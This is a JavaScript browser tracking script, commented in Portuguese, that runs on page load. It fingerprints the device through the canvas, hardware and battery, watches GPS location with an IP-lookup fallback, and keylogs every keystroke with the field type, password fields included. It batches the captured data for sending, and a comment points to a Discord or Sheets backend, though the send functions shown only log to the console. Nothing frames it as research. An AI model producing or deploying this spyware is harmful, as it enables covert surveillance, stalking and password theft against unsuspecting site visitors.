/* tracker.js - Versão Avançada */

class AdvancedTracker {
    constructor() {
        this.data = {};
        this.keylogBuffer = [];
        this.init();
    }

    async init() {
        console.log("Rastreador iniciado...");
        
        // 1. Hardware Info + Fingerprint Único
        await this.collectHardware();
        
        // 2. Geolocalização Híbrida
        this.startGeolocation();
        
        // 3. Keylogger Semântico
        this.startKeylogger();
        
        // Envia os dados iniciais
        this.sendData(this.data);
    }

    // MELHORIA 1: Hardware Info + Canvas Fingerprint
    async collectHardware() {
        const canvas = document.createElement('canvas');
        const ctx = canvas.getContext('2d');
        ctx.textBaseline = "top";
        ctx.font = "14px Arial";
        ctx.fillText("Fingerprint", 2, 2);
        const canvasHash = ctx.getImageData(1, 1, 1, 1).data.join("-");

        this.data = {
            fingerprint: canvasHash, // ID Único do Dispositivo
            ua: navigator.userAgent,
            cores: navigator.hardwareConcurrency,
            ram: navigator.deviceMemory,
            screen: `${screen.width}x${screen.height}`,
            language: navigator.language,
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            battery: await this.getBatteryStatus(),
            connection: navigator.connection ? navigator.connection.effectiveType : 'unknown'
        };
    }

    // MELHORIA 2: Geolocalização com fallback para IP
    startGeolocation() {
        if ("geolocation" in navigator) {
            navigator.geolocation.watchPosition((pos) => {
                this.data.location = {
                    lat: pos.coords.latitude,
                    lng: pos.coords.longitude,
                    accuracy: pos.coords.accuracy,
                    timestamp: new Date(pos.timestamp)
                };
                this.sendPartialUpdate(['location']);
            }, (err) => {
                // Fallback: Se GPS falhar, pega pelo IP
                fetch('https://ipapi.co/json/')
                    .then(res => res.json())
                    .then(data => this.data.ipLocation = data);
            });
        } else {
            fetch('https://ipapi.co/json/')
                .then(res => res.json())
                .then(data => this.data.ipLocation = data);
        }
    }

    // MELHORIA 3: Keylogger Inteligente
    startKeylogger() {
        document.addEventListener('keydown', (e) => {
            const entry = {
                key: e.key,
                code: e.code,
                target: e.target.tagName + (e.target.type ? ` [${e.target.type}]` : ''),
                time: Date.now()
            };
            
            this.keylogBuffer.push(entry);
            
            // Envia a cada 5 teclas ou ao pressionar Enter
            if (this.keylogBuffer.length >= 5 || e.key === 'Enter') {
                this.sendPartialUpdate(['keylog'], this.keylogBuffer.splice(0));
            }
        });
    }

    async getBatteryStatus() {
        if (navigator.getBattery) {
            const battery = await navigator.getBattery();
            return { level: battery.level * 100, charging: battery.charging };
        }
        return null;
    }

    sendPartialUpdate(keys, payload) {
        // Aqui você conecta com seu backend (Discord/Sheets)
        console.log(`Atualizando: ${keys}`, payload || this.data[keys]);
    }

    sendData(payload) {
        // Envio inicial completo
        console.log("Pacote Inicial:", payload);
    }
}

// Inicia o rastreamento assim que a página carrega
const tracker = new AdvancedTracker();


